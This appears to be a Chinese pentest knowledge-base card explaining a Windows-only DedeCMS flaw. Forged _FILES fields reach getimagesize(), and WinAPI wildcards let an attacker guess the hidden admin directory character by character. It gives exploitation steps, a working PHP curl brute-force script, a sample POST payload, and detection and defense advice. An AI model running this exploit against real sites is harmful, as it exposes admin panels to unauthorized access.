---
id: web-php-windows-dedecms-tags-fake-files-getimagesize-wildcard-admin-path-brute
title: DedeCMS（Windows）tags.php 伪造 _FILES 数组触发 uploadsafe 的 getimagesize：借 WinAPI 通配符 < 逐位爆破后台目录，响应无 Upload filetype not allow ! 即命中
type: scenario
domain: web
path: web/php
technique: dedecms-tags-fake-files-getimagesize-windows-wildcard-oracle-admin-path-brute
tags:
- php
- windows
- dedecms
- getimagesize
- wildcard
- oracle
- directory-enumeration
- file-upload
- fake-files-array
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1472
  verified_at: '2026-12-21T13:37:36+08:00'
  notes: 已对照原文与全部7图（含3个GIF抽帧）核对：WinAPI FindFirstFileExW 通配语义（< = *、> = ?、双引号 = .）、PHP getimagesize→tsrm_realpath_r→FindFirstFileExW 调用链、tags.php→common.inc.php→uploadsafe.inc.php→getimagesize 入口、uploadsafe 核心代码、exp（v5.6 img/ 与 v5.7 images/、curl POST 伪造 _FILES、响应无 Upload filetype not allow ! 即命中、0-9/A-Z 枚举）均与原文一致；卡内无赛事/课程/作者名；dedup=new（top related 0.9059 同入口 SSRF 卡、0.8867 通配符写侧卡等均非同链），与既有通用通配符 oracle 卡的差异说明成立；未实机复现。
url: /docs/web/php/web-php-windows-dedecms-tags-fake-files-getimagesize-wildcard-admin-path-brute/
draft: false
kb_aliases:
- DedeCMS getimagesize 通配符爆后台
- uploadsafe getimagesize 目录猜解
- _FILES tmp_name Windows 通配符
- DedeCMS 后台路径猜解
- Windows 通配符 getimagesize oracle
- admin_top_logo.gif 存在性判断
---

## 一句话结论

Windows 下 PHP 的文件函数最终调用 WinAPI `FindFirstFileExW()`，对 `<`（等价 `*`）、`>`（等价 `?`）、`"`（等价 `.`）按通配符解释。DedeCMS 前台 `tags.php` 在请求存在 `$_FILES` 时会经 `common.inc.php` 引入 `uploadsafe.inc.php`，后者对上传数组调用 `getimagesize($$_key)`；攻击者用普通 urlencoded POST 伪造 `_FILES[b4dboy][tmp_name]=./<已猜前缀><单个字符></img/admin_top_logo.gif`（v5.6；v5.7 为 `</images/admin_top_logo.gif`），若该前缀+字符能通配匹配到含 `admin_top_logo.gif` 的后台目录，则 `getimagesize` 返回数组、响应不再出现 `Upload filetype not allow !`——据此按字符（0-9、A-Z）逐位穷举即可猜出后台目录路径，进而访问后台登录页。

## 原理

- **WinAPI 通配语义**：PHP 在 Windows 上的文件操作（`getimagesize` 内部 `tsrm_realpath_r → FindFirstFileExW`）把路径里的 `<` 当 `*`（匹配任意字符）、`>` 当 `?`、`"` 当 `.`。任何走该 API 的 PHP 文件函数（getimagesize、file_exists、file_get_contents、fopen、include 等）都有此特性（原文从 `php-src/ext/standard/image.c` 的 `PHP_FUNCTION(getimagesize) → php_getimagesize_from_any → tsrm_realpath_r → FindFirstFileExW` 追踪确认）。
- **本地验证**：把 `$_GET['img']` 交给 `getimagesize()` 的测试页，目录实际名为 `asdasdasd`，请求 `img=C:\<webroot>\a<\1.png`：`a<` 通配到 `asdasdasd` 且其下有 `1.png`，`getimagesize` 成功 → 页面输出 `ok`，证明 `<` 可匹配任意长度的剩余目录名。
- **DedeCMS 入口**：`tags.php` → `common.inc.php`（第 148 行左右：`if($_FILES){ require_once(DEDEINC.'/uploadsafe.inc.php'); }`）→ `uploadsafe.inc.php` 核心：
  ```php
  if(in_array(strtolower(trim(${$_key.'_type'})), $imtypes))
  {
      $image_dd = @getimagesize($$_key);
      if (!is_array($image_dd)) { exit('Upload filetype not allow !'); }
  }
  ```
  `$_key` 循环自 `$_FILES`，`$$_key`（变量变量）取到攻击者提交的 `tmp_name` 路径，`type` 需为 `image/gif` 等白名单值才会进入 `getimagesize`。
- **为什么能爆破目录**：`tmp_name` 完全由攻击者用 POST 字段 `_FILES[...]` 指定。把路径写成 `./<前缀><候选字符></img/admin_top_logo.gif`：`<`（=`*`）可吞掉目录名剩余部分，只要存在某个后台目录名以「前缀+候选字符」开头且其下存在 `img/admin_top_logo.gif`（v5.7 为 `images/admin_top_logo.gif`），`getimagesize` 就成功，页面不输出 `Upload filetype not allow !`；否则输出该错误。以「是否出现该错误串」为 1 bit oracle，逐位穷举 0-9、a-z（exp 按 ASCII 48-57、65-90，输出 `strtolower`）即可恢复完整后台目录名。
- **前提**：目标为 Windows + PHP + DedeCMS；后台目录内有已知文件名/路径的图片（`admin_top_logo.gif`）作为存在性锚点；`uploadsafe.inc.php` 的 `getimagesize` 分支未修补。

## 触发条件

- 目标 DedeCMS 运行在 Windows + PHP（`FindFirstFileExW` 通配语义生效；Linux 上无效）。
- `/tags.php` 可未授权访问；`common.inc.php` 检测到 `$_FILES` 后会引入 `uploadsafe.inc.php`，且 `uploadsafe.inc.php` 对 `type` 在白名单（`image/gif` 等）时执行 `getimagesize($$_key)`、失败 `exit('Upload filetype not allow !')`。
- 目标存在可被访问的后台目录，且其中含固定路径的图片文件（`img/admin_top_logo.gif` 或 v5.7 的 `images/admin_top_logo.gif`）。
- 攻击者可发普通表单 POST 伪造 `_FILES[...][tmp_name]` 等字段，并能区分两种响应。

## 利用步骤

1. 确认目标为 Windows + DedeCMS（版本 5.6/5.7 影响 `img`/`images` 路径）；访问 `/tags.php` 存在。
2. 本地/探测确认伪造 `_FILES` 可进入 `getimagesize`：POST `dopost=save&_FILES[b4dboy][tmp_name]=...&_FILES[b4dboy][name]=0&_FILES[b4dboy][size]=0&_FILES[b4dboy][type]=image/gif`，观察无匹配时响应出现 `Upload filetype not allow !`。
3. 逐位爆破后台目录：起始 `$path=''`，对候选字符 `chr(i)`（i 为 48-57、65-90 即 0-9、A-Z）构造 `tmp_name='./'.$path.chr(i).'</img/admin_top_logo.gif'`（v5.7 换成 `</images/admin_top_logo.gif`）发 POST；响应正则 `/(Upload filetype not allow !)/i` 不匹配 → 该字符命中，`$path .= chr(i)` 并继续下一位；连续全部候选都报错说明目录名已猜完。
4. 用得到的路径拼后台地址访问（如 `/<目录>/login.php`）确认进入 DedeCMS 后台登录页。
5. 结合弱口令/后台漏洞继续（不在本卡范围）。

## PoC

```php
// 原文 exp 核心（PHP CLI 运行；按需调整目标 URL 与版本）
function my_func($url, $path = '') {
    $ch = curl_init($url);
    $i = 48;
    global $version;
    while ($i <= 90) {
        if ((48 <= $i && $i <= 57) or (65 <= $i && $i <= 90)) {
            if ($version != '5.7') {
                $admin_path = './' . $path . chr($i) . '</img/admin_top_logo.gif';      // v5.6 及以下
            } else {
                $admin_path = './' . $path . chr($i) . '</images/admin_top_logo.gif';   // v5.7
            }
            $data = 'dopost=save&_FILES[b4dboy][tmp_name]=' . $admin_path
                  . '&_FILES[b4dboy][name]=0&_FILES[b4dboy][size]=0&_FILES[b4dboy][type]=image/gif';
            curl_setopt_array($ch, array(
                CURLOPT_USERAGENT => 'Firefox/58.0',
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => $data,
            ));
            $response = curl_exec($ch);
            if (!preg_match('/(Upload filetype not allow !)/i', $response)) {
                $path = $path . chr($i);
                return $path;
            }
        }
        $i++;
    }
}
// 外层：$path = my_func($url, $path) 循环直到返回空/全部候选失败，逐字符拼出完整后台目录
```

```text
# 单次探测示意（前缀 "a" 候选 "d" 命中时）
POST /tags.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

dopost=save&_FILES[b4dboy][tmp_name]=./ad</img/admin_top_logo.gif&_FILES[b4dboy][name]=0&_FILES[b4dboy][size]=0&_FILES[b4dboy][type]=image/gif
# 命中：响应无 "Upload filetype not allow !"
# 不命中：响应含 "Upload filetype not allow !"
```

```php
// 本地验证页（原文 test.php）
<?php
$a = $_GET['img'];
if (@getimagesize($a)) { echo "ok"; } else { echo "no"; }
// 访问 test.php?img=C:\<webroot>\a<\1.png → ok（匹配到 asdasdasd\1.png）
```

## 变体与关联

- 同原语通用卡：[[web-php-windows-wildcard-function-oracle-name-guess]]（Windows PHP 通配符 oracle 逐位猜目录/文件名；本卡是其在 DedeCMS `uploadsafe.inc.php` getimagesize 伪造 `$_FILES` 入口上的具体利用，含真实入口与响应 oracle）。
- 同入口另一种利用：[[web-generic-ssrf-dedecms-tags-php-fake-files-tmpname-getimagesize]]（同一个 `tags.php / _FILES[lsa][tmp_name]` 注入，把 tmp_name 换成 URL 形成 SSRF 打 127.0.0.1 接口）。
- 相关：[[web-php-windows-filename-wildcard-shortname-guess-read]]（用 `<` + 8.3 短名读文件）、[[web-generic-file-upload-windows-wildcard-filename-overwrite-php]]（通配符覆盖写 getshell）、[[pentest-recon-windows-shortname-wildcard-url-access-download]]。
- 变体：把 `admin_top_logo.gif` 换成后台目录内其他已知存在的图片/文件即可；字符集可扩展小写字母/符号；v5.7 使用 `images/` 路径。
- 边界：Linux 目标无效；DedeCMS 修补 `uploadsafe.inc.php` 对伪造 `$_FILES` 的信任、后台目录不含已知图片、或 `type` 非白名单值时不成立。

## 检测与防御

- 防御：DedeCMS 升级/修补 `uploadsafe.inc.php`，用 `is_uploaded_file()` 校验 `$_FILES[...][tmp_name]` 源自真实上传而非请求字段；不要用用户可控路径调 `getimagesize` 等流包装器函数；Windows 上限制请求路径特殊字符；对 `/tags.php` 的 `dopost=save` 异常 POST 做 WAF 规则（`_FILES[`、`<`/`>` 通配符）。
- 检测：POST body 中出现 `_FILES[...][tmp_name]=./` 且路径含 `<`/`>`/`"`；同一 IP 对 `tags.php` 高频 POST（每字符 36 次尝试的节奏）且响应在 `Upload filetype not allow !` 间切换；Web 日志中 `tags.php` 的异常 `dopost=save` 请求。
